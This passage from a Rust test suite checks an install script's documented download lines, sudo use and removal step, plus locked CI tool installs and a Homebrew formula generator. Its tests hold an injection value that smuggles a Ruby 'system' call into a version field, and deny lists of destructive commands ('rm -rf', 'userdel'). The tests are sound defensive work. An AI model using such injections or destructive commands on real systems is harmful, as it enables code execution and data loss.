    /// "Install with the script" of `docs/server/install.md` gives the line of the latest release
    /// and the line of one tag at the address of the release asset, each into a file that `sh` then
    /// runs. Each command of the section that names one release names the same one. The table of the arguments names each
    /// argument of the usage text of the script, and no other. Break: pipe a line into `sh`, change
    /// the owner in an address, change the tag or the version in one line alone, or drop a row of the table.
    #[test]
    fn the_manual_gives_the_line_and_the_arguments_of_the_script() {
        let page = super::root().join("docs/server/install.md");
        let page = std::fs::read_to_string(&page).expect("install.md");
        let (_, section) = page
            .split_once("## Install with the script\n")
            .expect("the section of the script");
        let section = section.split("\n## ").next().unwrap_or_default();
        let releases = format!("{}/releases", env!("CARGO_PKG_REPOSITORY"));
        let fetch = "curl --proto '=https' --tlsv1.2 -fsSLo tadoru-install.sh";
        let lines: Vec<&str> = section
            .lines()
            .filter(|line| line.starts_with("curl ") && line.contains(" && "))
            .collect();
        let [tagged, latest] = lines[..] else {
            panic!("the line of a tag and the line of the latest release: {lines:?}");
        };
        assert_eq!(
            latest,
            format!("{fetch} {releases}/latest/download/tadoru-install.sh && sh tadoru-install.sh")
        );
        let version = tagged
            .split_once(" --version ")
            .and_then(|(_, rest)| rest.split(' ').next())
            .expect("the version of the line of a tag");
        tadoru_core::Version::parse_tag(&format!("v{version}")).expect("a version of a release");
        let download = format!("{fetch} {releases}/download/v{version}/tadoru-install.sh");
        let run = format!("sh tadoru-install.sh --version {version} --start");
        assert_eq!(tagged, format!("{download} && {run}"));
        // The same line as separate commands.
        assert!(
            section.contains(&format!("\n{download}\nless tadoru-install.sh\n{run}\n")),
            "the separate commands"
        );
        // The list of the sums and the upgrade are of the same release.
        let sums = format!("curl --proto '=https' -fLO {releases}/download/v{version}/SHA256SUMS");
        let upgrade = format!("sh tadoru-install.sh --version {version} --upgrade --start");
        for text in [
            format!("\n{sums}\nsha256sum --check --ignore-missing SHA256SUMS\n"),
            format!("\n{download}\n{upgrade}\n"),
        ] {
            assert!(
                section.contains(&text),
                "the section does not hold {text:?}"
            );
        }
        // No download of a release goes into a pipe.
        let downloads = |line: &&str| line.starts_with("curl ") && line.contains("/releases/");
        for line in page.lines().filter(downloads) {
            assert!(!line.contains('|'), "a download into a pipe: {line}");
        }

        let long = |text: &str| -> std::collections::BTreeSet<String> {
            text.split(|c: char| !c.is_ascii_lowercase() && c != '-')
                .filter(|word| word.starts_with("--") && word.len() > 2)
                .map(str::to_owned)
                .collect()
        };
        let script = script();
        let usage = script
            .split_once("\tusage() {\n")
            .and_then(|(_, rest)| rest.split_once("\n\t}\n"))
            .map(|(usage, _)| usage)
            .expect("the usage text");
        let rows: String = section
            .lines()
            .filter(|line| line.starts_with("| `-"))
            .filter_map(|line| line.split('|').nth(1))
            .collect();
        let named = long(&rows);
        assert_eq!(named, long(usage), "the arguments of the page");
        assert!(named.len() > 7, "the table was read: {named:?}");
    }

    /// Whether `word` stands in `line` as a word of its own.
    fn has_word(line: &str, word: &str) -> bool {
        let part = |c: char| c.is_ascii_alphanumeric() || c == '_' || c == '-';
        line.match_indices(word).any(|(at, _)| {
            !line[..at].chars().next_back().is_some_and(part)
                && !line[at + word.len()..].chars().next().is_some_and(part)
        })
    }

    /// Each function that the body defines, by its name, with the range of its lines: from the
    /// line `\tname() {` to the first line `\t}` after it.
    fn functions(lines: &[&str]) -> Vec<(String, std::ops::Range<usize>)> {
        let mut out = Vec::new();
        for (at, line) in lines.iter().enumerate() {
            let Some(name) = line
                .strip_prefix('\t')
                .and_then(|rest| rest.strip_suffix("() {"))
            else {
                continue;
            };
            if name.is_empty() || !name.chars().all(|c| c.is_ascii_lowercase() || c == '_') {
                continue;
            }
            let end = at
                + lines[at..]
                    .iter()
                    .position(|line| *line == "\t}")
                    .unwrap_or_else(|| panic!("the end of the function {name}"));
            out.push((name.to_string(), at..end + 1));
        }
        out
    }

    /// The script runs under `set -eu`, and its body is one function that the last line calls,
    /// so a shell that reads it from a pipe cut short runs none of it. Break: move a check out of
    /// the function, or drop `-u`.
    #[test]
    fn the_body_is_one_function_called_on_the_last_line_under_set_eu() {
        let text = script();
        assert!(text.starts_with("#!/bin/sh\n"), "the first line");
        assert!(text.ends_with("\ntadoru_install \"$@\"\n"), "the last line");
        // The lines at column 0 that are not comments: `set -eu`, the head and the end of the
        // function, and the call.
        // The line `'` closes the newline that the body keeps in a variable.
        let top: Vec<&str> = text
            .lines()
            .filter(|line| !line.is_empty() && !line.starts_with('#'))
            .filter(|line| !line.starts_with('\t') && *line != "'")
            .collect();
        assert_eq!(
            top,
            [
                "set -eu",
                "tadoru_install() {",
                "}",
                "tadoru_install \"$@\""
            ],
            "the lines at column 0"
        );
        // Every line between the head and the end of the function is inside it, as a tab or a
        // blank shows. A heredoc body of the function is indented too.
        let lines: Vec<&str> = text.lines().collect();
        let head = lines
            .iter()
            .position(|line| *line == "tadoru_install() {")
            .expect("the head of the function");
        let end = lines
            .iter()
            .position(|line| *line == "}")
            .expect("the end of the function");
        assert!(head < end, "the function ends after its head");
        assert!(
            lines[end + 1..]
                .iter()
                .all(|line| line.is_empty() || *line == "tadoru_install \"$@\""),
            "nothing but the call after the function"
        );
        assert_eq!(
            lines[..head]
                .iter()
                .filter(|line| !line.is_empty() && !line.starts_with('#'))
                .collect::<Vec<_>>(),
            [&"set -eu"],
            "nothing but set -eu before the function"
        );
    }

    /// The script names no file and no tool of the resolver of the machine, which it never
    /// changes. Break: write a line that runs `resolvectl`.
    #[test]
    fn the_script_names_no_part_of_the_resolver() {
        let text = script();
        for name in [
            "resolv.conf",
            "/etc/resolver",
            "systemd-resolved",
            "resolvectl",
            "NetworkManager",
            "nmcli",
            "dhcpcd",
            "networksetup",
            "scutil",
        ] {
            assert!(!text.contains(name), "the script names {name}");
        }
    }

    /// `sudo` runs only in `install_step`, `start_step` and `remove_step`. Elsewhere the word is
    /// only a text that the script prints, or the check that looks for the program, and such a
    /// line runs no command of its own. `install_step` holds the call, and the body calls it once,
    /// after the stop of `--check-only`, which comes after the last check of the fetch. Break:
    /// call `sudo -v` in the check of root, or run the install step before the fetch.
    #[test]
    fn sudo_runs_only_in_the_steps_that_need_root() {
        let text = script();
        let lines: Vec<&str> = text.lines().collect();
        let functions = functions(&lines);
        let steps = ["install_step", "start_step", "remove_step"];
        let inside_a_step = |at: usize| {
            functions
                .iter()
                .any(|(name, range)| steps.contains(&name.as_str()) && range.contains(&at))
        };
        let mut printed = 0;
        let mut texts: Vec<String> = Vec::new();
        for (at, line) in lines.iter().enumerate() {
            let code = line.trim();
            if code.starts_with('#') || !has_word(code, "sudo") || inside_a_step(at) {
                continue;
            }
            // A variable that holds a text with sudo, as `step_text="sudo sh install.sh"`.
            let assigned = code
                .split_once("=\"")
                .filter(|(name, rest)| {
                    !name.is_empty()
                        && name.chars().all(|c| c.is_ascii_lowercase() || c == '_')
                        && rest.ends_with('"')
                        && !rest[..rest.len() - 1].contains('"')
                })
                .map(|(name, _)| name.to_string());
            if let Some(name) = &assigned {
                texts.push(name.clone());
            }
            let text_only = ["say \"", "fail ", "soft_fail ", "printf '", "\""]
                .iter()
                .any(|head| code.starts_with(head))
                || assigned.is_some();
            let looks_for_it = code.contains("command -v sudo >/dev/null 2>&1");
            assert!(
                text_only || looks_for_it,
                "line {}: sudo outside the steps that need root: {code}",
                at + 1
            );
            assert!(
                !code.contains("$(") && !code.contains('`') && !has_word(code, "eval"),
                "line {}: a text with sudo runs a command: {code}",
                at + 1
            );
            printed += 1;
        }
        assert!(printed > 0, "the texts with sudo are read");
        // A variable with such a text is only ever expanded inside a text, never run.
        assert!(!texts.is_empty(), "the variables with sudo are read");
        for name in &texts {
            for (at, line) in lines.iter().enumerate() {
                let code = line.trim();
                for head in [
                    format!("${name}"),
                    format!("\"${name}"),
                    format!("${{{name}"),
                ] {
                    assert!(
                        !code.starts_with(&head) && !code.contains(&format!("; {head}")),
                        "line {}: the text of {name} runs as a command: {code}",
                        at + 1
                    );
                }
            }
        }
        // The install step holds the call, and runs the installer of the archive with `sh`.
        let (_, range) = functions
            .iter()
            .find(|(name, _)| name == "install_step")
            .expect("the function install_step");
        let calls: Vec<&str> = lines[range.clone()]
            .iter()
            .map(|line| line.trim())
            .filter(|line| has_word(line, "sudo"))
            .collect();
        assert_eq!(
            calls,
            ["sudo sh \"$unpack/install.sh\" \"$@\""],
            "the call of the install step"
        );
        // Its arguments are the binary of the archive, and the flag of a start.
        let arguments: Vec<&str> = lines[range.clone()]
            .iter()
            .map(|line| line.trim())
            .filter(|line| line.starts_with("set "))
            .collect();
        assert_eq!(
            arguments,
            [
                "set -- --binary \"$unpack/tadoru\"",
                "set -- \"$@\" --no-next-steps",
            ],
            "the arguments of the installer"
        );
        // One call of the step, after the stop of --check-only.
        let uses: Vec<usize> = lines
            .iter()
            .enumerate()
            .filter(|(at, line)| has_word(line, "install_step") && !range.contains(at))
            .filter(|(_, line)| !line.trim().starts_with('#'))
            .map(|(at, _)| at)
            .collect();
        assert_eq!(uses.len(), 1, "one call of install_step: {uses:?}");
        let check_only_stop = lines
            .iter()
            .rposition(|line| line.trim() == "if [ \"$check_only\" = 1 ]; then")
            .expect("the stop of --check-only");
        let binary_check = lines
            .iter()
            .position(|line| line.trim() == "say \"binary: $said runs on this machine\"")
            .expect("the last check of the fetch");
        assert!(
            binary_check < check_only_stop && check_only_stop < uses[0],
            "the install step comes after the last check of the fetch and the stop of --check-only"
        );
        assert!(has_word("a sudo b", "sudo") && !has_word("sudoers", "sudo"));
    }

    /// The start runs as root through one helper of `start_step`, `as_root`, which holds the `sudo`
    /// of the step: plain for the commands of the service, and `sudo -n` for the wait, beside the
    /// one `sudo -n true` that checks that sudo still keeps the password. Each call of the helper
    /// is a command of this list, with words of the script and values that the script checked,
    /// and no line outside the step calls it. The health loop and
    /// the reads of the log are in the step too. The body calls the step twice: after the install
    /// step, and for the same version where `--check-only` is not set. Break: call `as_root` outside
    /// the step, read the log of the unit before the start, or start where `--check-only` stops.
    #[test]
    fn the_start_runs_as_root_only_in_start_step() {
        let text = script();
        let lines: Vec<&str> = text.lines().collect();
        let functions = functions(&lines);
        let (_, range) = functions
            .iter()
            .find(|(name, _)| name == "start_step")
            .expect("the function start_step");
        let inside: Vec<&str> = lines[range.clone()]
            .iter()
            .map(|line| line.trim())
            .collect();
        let sudo: Vec<&&str> = inside
            .iter()
            .filter(|line| has_word(line, "sudo") && !line.starts_with('#'))
            .filter(|line| !line.contains("${start_sudo}") && !line.starts_with("start_sudo="))
            .filter(|line| {
                !["start_failed \"", "say \"", "\""]
                    .iter()
                    .any(|head| line.starts_with(head))
            })
            .collect();
        assert_eq!(
            sudo,
            [
                &"sudo \"$@\"",
                &"sudo -n \"$@\"",
                &"sudo -n true </dev/null 2>/dev/null || cache_code=$?"
            ],
            "the sudo of the start"
        );
        let calls: Vec<&str> = inside
            .iter()
            .copied()
            .filter(|line| has_word(line, "as_root") && !line.starts_with('#'))
            .filter(|line| *line != "as_root() {")
            .collect();
        assert_eq!(
            calls,
            [
                "log_text=$(as_root timeout 30 journalctl \"_SYSTEMD_INVOCATION_ID=$start_invocation\" -n 20 --no-pager 2>&1 </dev/null) || log_code=$?",
                "log_text=$(as_root timeout 30 journalctl -u \"$unit_name\" -n 20 --no-pager 2>&1 </dev/null) || log_code=$?",
                "as_root timeout 300 systemctl \"$@\" \"$unit_name\" </dev/null || start_code=$?",
                "as_root true </dev/null || cache_code=$?",
                "journal=$(as_root timeout 30 journalctl \"_SYSTEMD_INVOCATION_ID=$start_invocation\" -n 200 -o cat --no-pager 2>/dev/null </dev/null) || journal_code=$?",
                "health_said=$(as_root timeout 10 env -i \"$binary_dir/tadoru\" health 2>/dev/null </dev/null) || health_code=$?",
                "served=$(as_root stat -L -c '%d:%i' \"/proc/$main_pid/exe\" 2>/dev/null </dev/null) || served=\"\"",
            ],
            "the commands of the start that run as root"
        );
        // systemctl changes the service with these words alone.
        let commands: Vec<&str> = inside
            .iter()
            .copied()
            .filter(|line| line.starts_with("start_command "))
            .collect();
        assert_eq!(
            commands,
            [
                "start_command enable",
                "start_command restart",
                "start_command enable --now"
            ],
            "the commands of the service"
        );
        // The values in the commands are checked first: the invocation and the main process.
        let at = |line: &str| {
            inside
                .iter()
                .position(|found| *found == line)
                .unwrap_or_else(|| panic!("no line {line}"))
        };
        let journal = at(
            "journal=$(as_root timeout 30 journalctl \"_SYSTEMD_INVOCATION_ID=$start_invocation\" -n 200 -o cat --no-pager 2>/dev/null </dev/null) || journal_code=$?",
        );
        let hex = at("case $run_invocation in *[!0123456789abcdef]*) run_invocation=\"\" ;; esac");
        let length = at("[ ${#run_invocation} = 32 ] || run_invocation=\"\"");
        assert!(
            hex < length && length < journal,
            "the invocation is checked before the log is read"
        );
        assert!(
            at("start_invocation=$run_invocation")
                < at(
                    "say \"wait: tadoru health every 2 seconds, for up to 120 seconds, and up to 30 minutes while a database migrates\""
                ),
            "the run is read once before the wait"
        );
        assert!(
            at("'' | 0 | *[!0123456789]*)")
                < at(
                    "served=$(as_root stat -L -c '%d:%i' \"/proc/$main_pid/exe\" 2>/dev/null </dev/null) || served=\"\""
                ),
            "the main process is checked before its file is read"
        );
        // No line outside the step names as_root, the health loop or a read of the log.
        for (at, line) in lines.iter().enumerate() {
            let code = line.trim();
            if range.contains(&at) || code.starts_with('#') {
                continue;
            }
            assert!(!has_word(code, "as_root"), "line {}: {code}", at + 1);
            assert!(
                !code.contains("tadoru\" health") && !code.contains("tadoru health\""),
                "line {}: {code}",
                at + 1
            );
            if has_word(code, "journalctl") {
                assert!(
                    code.starts_with("need_tools ") || code.starts_with("systemctl | journalctl)"),
                    "line {}: journalctl outside the start: {code}",
                    at + 1
                );
            }
        }
        // Two calls of the step: for the same version where --check-only is not set, and after
        // the install step.
        let uses: Vec<usize> = lines
            .iter()
            .enumerate()
            .filter(|(at, line)| has_word(line, "start_step") && !range.contains(at))
            .filter(|(_, line)| !line.trim().starts_with('#'))
            .map(|(at, _)| at)
            .collect();
        assert_eq!(uses.len(), 2, "two calls of start_step: {uses:?}");
        let same = lines
            .iter()
            .position(|line| {
                line.trim() == "if [ \"$have_unit\" = 1 ] && [ \"$check_only\" = 0 ]; then"
            })
            .expect("the branch of the same version");
        let lower = lines
            .iter()
            .position(|line| line.trim() == "lt)")
            .expect("the branch of an older version");
        assert!(
            same < uses[0] && uses[0] < lower,
            "the first call is in the branch of the same version"
        );
        assert_eq!(lines[uses[0]].trim(), "start_step same");
        let install = lines
            .iter()
            .position(|line| line.trim() == "install_step || install_code=$?")
            .expect("the call of the install step");
        assert!(
            install < uses[1],
            "the second call comes after the install step"
        );
        assert_eq!(lines[uses[1]].trim(), "start_step restart");
    }

    /// Check 6 looks up the tools that root alone runs with the directories of the programs of
    /// root added, in a subshell, so the path of the script never changes: no line sets `PATH`
    /// outside that subshell, and no line puts `PATH=` in front of a command. Break: set `PATH`
    /// for the rest of the run, or look up `useradd` on the path of the user alone.
    #[test]
    fn check_6_looks_up_the_tools_of_root_in_a_subshell() {
        let text = script();
        let lines: Vec<&str> = text.lines().map(str::trim).collect();
        let sets: Vec<(usize, &str)> = lines
            .iter()
            .copied()
            .enumerate()
            .filter(|(_, line)| !line.starts_with('#') && line.contains("PATH="))
            .filter(|(_, line)| !line.contains("CDPATH=''"))
            .collect();
        assert_eq!(
            sets.iter().map(|(_, line)| *line).collect::<Vec<_>>(),
            ["PATH=\"$PATH:$root_path\""],
            "the one change of PATH"
        );
        let at = sets[0].0;
        assert_eq!(lines[at - 1], "(", "the change of PATH opens a subshell");
        assert_eq!(lines[at + 1], "command -v \"$tool\"");
        assert!(
            lines[at + 2].starts_with(") >/dev/null 2>&1 || missing="),
            "the subshell ends after the lookup"
        );
        assert_eq!(
            lines
                .iter()
                .filter(|line| line.starts_with("root_path="))
                .collect::<Vec<_>>(),
            [&"root_path=\"/usr/local/sbin:/usr/sbin:/sbin\""],
            "the directories of root"
        );
        for call in [
            "need_tools soft_fail \"of the install and the start\" systemctl journalctl sleep --root install useradd",
            "need_tools soft_fail \"of the install\" systemctl --root install useradd",
        ] {
            assert!(lines.contains(&call), "check 6 lacks `{call}`");
        }
        assert_eq!(
            lines
                .iter()
                .filter(|line| line.starts_with("need_tools ") && line.contains("--root"))
                .count(),
            2,
            "only install and useradd are tools of root"
        );
    }

    /// The removal runs as root through one helper of `remove_step`, `remove_as_root`, which holds
    /// the `sudo` of the step. Its commands are this list: the service, the binary, the copy that an
    /// install left, and the unit, each a constant that the head of the body sets once. No line of the step names a root or
    /// the account. Outside the step, the commands that remove the roots and the account are
    /// printed and never run. The body calls the step once, in the branch of `--uninstall`, after
    /// the read of the existing install and the stop of `--check-only`, and before the temporary
    /// directory. Break: add `rm -rf "$state_root"` to the step, run `userdel tadoru` after it, or
    /// call it before the stop of `--check-only`.
    #[test]
    fn the_removal_names_no_root_and_no_account() {
        let text = script();
        let lines: Vec<&str> = text.lines().collect();
        let functions = functions(&lines);
        let (_, range) = functions
            .iter()
            .find(|(name, _)| name == "remove_step")
            .expect("the function remove_step");
        let inside: Vec<&str> = lines[range.clone()]
            .iter()
            .map(|line| line.trim())
            .filter(|line| !line.starts_with('#'))
            .collect();
        for line in &inside {
            for word in [
                "config_root",
                "state_root",
                "/etc/tadoru",
                "/var/lib/tadoru",
                "/run/tadoru",
                "userdel",
                "groupdel",
                "deluser",
                "delgroup",
                "rm -r",
                "-rf",
                "-R",
                "eval",
            ] {
                assert!(!line.contains(word), "remove_step names {word}: {line}");
            }
        }
        let sudo: Vec<&&str> = inside
            .iter()
            .filter(|line| has_word(line, "sudo"))
            .collect();
        assert_eq!(
            sudo,
            [&"remove_sudo=\"sudo \"", &"sudo \"$@\""],
            "the sudo of the removal"
        );
        let helper: Vec<&&str> = inside
            .iter()
            .filter(|line| has_word(line, "remove_as_root") && **line != "remove_as_root() {")
            .collect();
        assert_eq!(
            helper,
            [
                &"remove_as_root \"$@\" </dev/null || remove_code=$?",
                &"remove_as_root timeout 300 systemctl reset-failed \"$unit_name\" </dev/null 2>/dev/null || reset_code=$?"
            ],
            "the two calls of the helper"
        );
        let runs: Vec<&str> = inside
            .iter()
            .copied()
            .filter(|line| has_word(line, "remove_run") && *line != "remove_run() {")
            .collect();
        assert_eq!(
            runs,
            [
                "remove_run timeout 300 systemctl disable --now \"$unit_name\"",
                "remove_run rm -f -- \"$binary_dir/tadoru\"",
                "remove_run rm -f -- \"$binary_dir/tadoru.new\"",
                "remove_run rm -f -- \"$unit_file\"",
                "remove_run timeout 300 systemctl daemon-reload",
            ],
            "the commands of the removal"
        );
        // Each name in those commands is a constant: one line sets it, and no line reads into it.
        for (name, value) in [
            ("binary_dir", "/usr/bin"),
            ("unit_file", "/etc/systemd/system/tadoru.service"),
            ("unit_name", "tadoru"),
        ] {
            let sets: Vec<&str> = lines
                .iter()
                .map(|line| line.trim())
                .filter(|line| {
                    line.contains(&format!("{name}="))
                        || (line.starts_with("read ") && has_word(line, name))
                        || line.starts_with(&format!("for {name} "))
                })
                .collect();
            assert_eq!(sets, [format!("{name}=\"{value}\"")], "the constant {name}");
        }
        // Outside the step, a removal of a root or of the account is a printed text alone. The
        // one other `rm -rf` is the trap that deletes the temporary directory.
        let trap = "trap 'if [ -n \"$work\" ]; then rm -rf -- \"$work\"; fi' EXIT";
        let mut printed = 0;
        for (at, line) in lines.iter().enumerate() {
            let code = line.trim();
            if code.starts_with('#') || range.contains(&at) {
                continue;
            }
            let removes = ["userdel", "groupdel", "deluser", "delgroup"]
                .iter()
                .any(|word| has_word(code, word))
                || code.contains("rm -r");
            if removes {
                assert!(
                    code.starts_with("say_command \"") || code == trap,
                    "line {}: {code}",
                    at + 1
                );
                printed += usize::from(code != trap);
            }
        }
        assert_eq!(
            printed, 2,
            "the two printed commands of the roots and the account"
        );
        assert!(
            lines
                .iter()
                .any(|line| line.trim() == "say_command \"rm -rf $config_root $state_root\"")
                && lines
                    .iter()
                    .any(|line| line.trim() == "say_command \"userdel tadoru\""),
            "the printed commands"
        );
        // One call of the step, after the read of the install and the stop of --check-only, and
        // before the temporary directory.
        let uses: Vec<usize> = lines
            .iter()
            .enumerate()
            .filter(|(at, line)| has_word(line, "remove_step") && !range.contains(at))
            .filter(|(_, line)| !line.trim().starts_with('#'))
            .map(|(at, _)| at)
            .collect();
        assert_eq!(uses.len(), 1, "one call of remove_step: {uses:?}");
        let at = |text: &str| {
            lines
                .iter()
                .position(|line| line.trim() == text)
                .unwrap_or_else(|| panic!("no line {text}"))
        };
        let read = at("if statp \"$binary_dir/tadoru\"; then");
        let stop =
            at("[ \"$first_failure\" != 0 ] || say \"every check passed. Nothing was removed.\"");
        let temporary = lines
            .iter()
            .position(|line| line.trim().starts_with("work=$(mktemp -d "))
            .expect("the temporary directory");
        assert!(
            read < stop && stop < uses[0] && uses[0] < temporary,
            "the removal comes after the read of the install and the stop of --check-only, and before the temporary directory"
        );
        assert_eq!(lines[uses[0]].trim(), "remove_step");
        assert_eq!(lines[stop + 1].trim(), "exit \"$first_failure\"");
    }
}

/// Every `mise install` of the release workflow runs locked, so mise refuses a download that
/// `mise.lock` lacks or that differs from it. A second install with no lock would take the tools
/// that the first one left out from the network unchecked.
#[test]
fn each_mise_install_of_the_release_runs_locked() {
    let workflow = release_workflow();
    let mut installs = 0;
    for line in live(&workflow) {
        if !line.contains("mise install") {
            continue;
        }
        installs += 1;
        let words: Vec<&str> = line.split_whitespace().collect();
        for setting in ["MISE_LOCKFILE=true", "MISE_LOCKED=true"] {
            assert!(
                words
                    .iter()
                    .take_while(|word| **word != "mise")
                    .any(|word| *word == setting),
                "a `mise install` of release.yml runs without {setting}: {line}"
            );
        }
    }
    assert_eq!(installs, 3, "release.yml runs mise install three times");
}

/// The console job of `ci.yml` installs Node and pnpm locked too: its runner is linux-x64, which
/// `mise.lock` covers.
#[test]
fn the_console_install_of_ci_runs_locked() {
    let ci = workflow("ci.yml");
    let installs: Vec<&str> = live(&ci)
        .into_iter()
        .filter(|line| line.contains("mise install"))
        .collect();
    assert_eq!(
        installs.len(),
        1,
        "ci.yml runs mise install once: {installs:?}"
    );
    for setting in ["MISE_LOCKFILE=true", "MISE_LOCKED=true"] {
        assert!(
            installs[0].split_whitespace().any(|word| word == setting),
            "the `mise install` of ci.yml runs without {setting}: {}",
            installs[0]
        );
    }
}

/// The platforms that the release builds on, as `mise.lock` names them.
const LOCKED_PLATFORMS: [&str; 2] = ["linux-x64", "macos-arm64"];

/// Each tool of `mise.toml` has an exact version and a checksum in `mise.lock` for each platform.
/// A pin by major, as Node had, has no entry in the lock, so its install never runs locked.
#[test]
fn each_tool_of_mise_toml_is_exact_and_locked_for_each_platform() {
    let manifest = std::fs::read_to_string(root().join("mise.toml")).expect("mise.toml");
    let lock = std::fs::read_to_string(root().join("mise.lock")).expect("mise.lock");
    let blocks: Vec<&str> = lock.split("\n\n").collect();
    let mut tools = 0;
    let mut in_tools = false;
    for line in live(&manifest) {
        if line.starts_with('[') {
            in_tools = line == "[tools]";
            continue;
        }
        if !in_tools {
            continue;
        }
        let (key, value) = line
            .split_once('=')
            .expect("a tool is `name = \"version\"`");
        let (key, version) = (key.trim(), value.trim().trim_matches('"'));
        tools += 1;
        let numbers: Vec<&str> = version.split('.').collect();
        assert!(
            numbers.len() == 3
                && numbers
                    .iter()
                    .all(|part| !part.is_empty() && part.bytes().all(|byte| byte.is_ascii_digit())),
            "{key} is pinned to {version:?}, not to an exact version"
        );
        let header = format!("[[tools.{key}]]");
        assert!(
            blocks.iter().any(|block| {
                block.lines().next() == Some(header.as_str())
                    && block
                        .lines()
                        .any(|line| line == format!("version = \"{version}\""))
            }),
            "mise.lock has no entry of {key} {version}"
        );
        for platform in LOCKED_PLATFORMS {
            let header = format!("[tools.{key}.\"platforms.{platform}\"]");
            let block = blocks
                .iter()
                .find(|block| block.lines().next() == Some(header.as_str()))
                .unwrap_or_else(|| panic!("mise.lock has no {platform} entry of {key}"));
            assert!(
                block.lines().any(|line| {
                    line.strip_prefix("checksum = \"sha256:")
                        .and_then(|rest| rest.strip_suffix('"'))
                        .is_some_and(|sum| {
                            sum.len() == 64 && sum.bytes().all(|byte| byte.is_ascii_hexdigit())
                        })
                }),
                "the {platform} entry of {key} has no sha256 checksum"
            );
        }
    }
    assert_eq!(tools, 4, "mise.toml names four tools");
}

/// The formula of a release, the script that pushes it to the tap, and the jobs of the macOS archive.
#[cfg(unix)]
mod homebrew {
    use std::path::{Path, PathBuf};
    use std::process::{Command, Output};

    use super::{BY_PLAN, jobs, packaged, release_workflow, root, steps};

    const VERSION: &str = "0.1.0-alpha.7";
    const TARGETS: [&str; 3] = ["linux-amd64", "linux-arm64", "macos-arm64"];

    fn job(name: &str) -> String {
        jobs(&release_workflow())
            .into_iter()
            .find(|(found, _)| found == name)
            .unwrap_or_else(|| panic!("release.yml has no job {name}"))
            .1
    }

    /// `SHA256SUMS` of `version`: the digest of each target is one digit 64 times.
    fn sums(version: &str) -> String {
        let archives = TARGETS.iter().zip(["a", "b", "c"]).map(|(target, digit)| {
            format!("{}  tadoru-{version}-{target}.tar.gz\n", digit.repeat(64))
        });
        let script = format!("{}  tadoru-install.sh\n", "d".repeat(64));
        archives.chain([script]).collect()
    }

    fn formula(dir: &Path, version: &str, sums: &str, more: &[&str]) -> Output {
        let file = dir.join("SHA256SUMS");
        std::fs::write(&file, sums).expect("the sums");
        Command::new(root().join("packaging/release/homebrew-formula.sh"))
            .arg(version)
            .arg(&file)
            .args(more)
            .output()
            .expect("the script starts")
    }

    fn text(output: &Output) -> String {
        assert!(
            output.status.success(),
            "{}",
            String::from_utf8_lossy(&output.stderr)
        );
        String::from_utf8(output.stdout.clone()).expect("text")
    }

    /// Each address stands beside the digest of its own archive.
    #[test]
    fn the_formula_names_each_archive_with_its_digest() {
        let dir = tempfile::tempdir().expect("a temporary directory");
        let found = text(&formula(dir.path(), VERSION, &sums(VERSION), &[]));
        let base = format!("https://github.com/bitcldr/tadoru/releases/download/v{VERSION}");
        let lines: Vec<&str> = found.lines().map(str::trim).collect();
        for (target, digit) in TARGETS.iter().zip(["a", "b", "c"]) {
            let url = format!("url \"{base}/tadoru-{VERSION}-{target}.tar.gz\"");
            let at = lines
                .iter()
                .position(|line| *line == url)
                .unwrap_or_else(|| panic!("the formula lacks {url}"));
            let digest = format!("sha256 \"{}\"", digit.repeat(64));
            let next = lines[at + 1..]
                .iter()
                .find(|line| line.starts_with("sha256"));
            assert_eq!(next, Some(&digest.as_str()), "{target}");
        }
        assert!(lines.contains(&format!("version \"{VERSION}\"").as_str()));
        // No build for an Intel Mac, and no macOS before the one that the binary is built for.
        assert!(lines.contains(&"depends_on arch: :arm64"));
        assert!(lines.contains(&"depends_on macos: :ventura"));
        assert!(job("build-macos").contains("MACOSX_DEPLOYMENT_TARGET: \"13.0\""));
        let other = text(&formula(
            dir.path(),
            VERSION,
            &sums(VERSION),
            &["file:///payload"],
        ));
        assert_eq!(found.replace(&base, "file:///payload"), other);
    }

    /// The runtime root is in the data directory: the server makes no parent of that root, so a
    /// path such as `var/run/tadoru` stops the first start. The limit of open files is that of the
    /// unit.
    #[test]
    fn the_service_starts_with_directories_that_the_server_makes_and_the_limit_of_the_unit() {
        let dir = tempfile::tempdir().expect("a temporary directory");
        let found = text(&formula(dir.path(), VERSION, &sums(VERSION), &[]));
        let roots = "--data-dir \"#{var}/tadoru\" --runtime-dir \"#{var}/tadoru/run\"";
        assert!(found.contains(roots), "{found}");
        assert!(!found.contains("#{var}/run"), "{found}");
        let limit = super::setting(&packaged("tadoru.service"), "LimitNOFILE").expect("a limit");
        assert!(found.contains(&format!("ulimit -n {limit}\n")), "{found}");
        assert!(found.contains("run opt_libexec/\"tadoru-service\""));
    }

    #[test]
    fn sums_without_an_archive_or_a_version_that_is_not_one_are_refused() {
        let dir = tempfile::tempdir().expect("a temporary directory");
        let good = sums(VERSION);
        let line = good.lines().nth(2).expect("the line of macOS");
        let cut = good.replace(&format!("{line}\n"), "");
        let twice = format!("{good}{line}\n");
        let short = good.replace(&"c".repeat(64), &"c".repeat(63));
        for (version, sums, said) in [
            (VERSION, cut.as_str(), "does not name"),
            (VERSION, &twice, "does not name"),
            (VERSION, &short, "does not name"),
            ("1.0\"; system \"x", &good, "is not the version"),
            ("", &good, "is not the version"),
        ] {
            let output = formula(dir.path(), version, sums, &[]);
            let error = String::from_utf8_lossy(&output.stderr).into_owned();
            assert!(
                !output.status.success() && error.contains(said),
                "{version}: {error}"
            );
            assert!(output.stdout.is_empty(), "a refusal wrote a formula");
        }
    }

    fn git(dir: &Path, args: &[&str]) -> String {
        let output = Command::new("git")
            .args(["-c", "user.name=t", "-c", "user.email=t@example.invalid"])
            .args([
                "-c",
                "commit.gpgsign=false",
                "-c",
                "init.defaultBranch=main",
            ])
            .args(args)
            .current_dir(dir)
            .env_remove("GIT_DIR")
            .env_remove("GIT_WORK_TREE")
            .output()
            .expect("git starts");
        assert!(
            output.status.success(),
            "git {args:?}: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        String::from_utf8(output.stdout).expect("text")
    }

    /// A tap with the formula of another program, as a bare repository in `dir`.
    fn tap(dir: &Path) -> PathBuf {
        let bare = dir.join("tap.git");
        git(dir, &["init", "-q", "--bare", "tap.git"]);
        git(dir, &["init", "-q", "seed"]);
        let seed = dir.join("seed");
        std::fs::create_dir(seed.join("Formula")).expect("the formulas");
        std::fs::write(seed.join("Formula/other.rb"), "class Other\n").expect("a formula");
        git(&seed, &["add", "."]);
        git(&seed, &["commit", "-q", "-m", "other"]);
        git(&seed, &["push", "-q", "../tap.git", "HEAD:main"]);
        bare
    }

    /// Pushes the formula of each version in turn, and gives what the script says and the version
    /// that the tap then has.
    #[test]
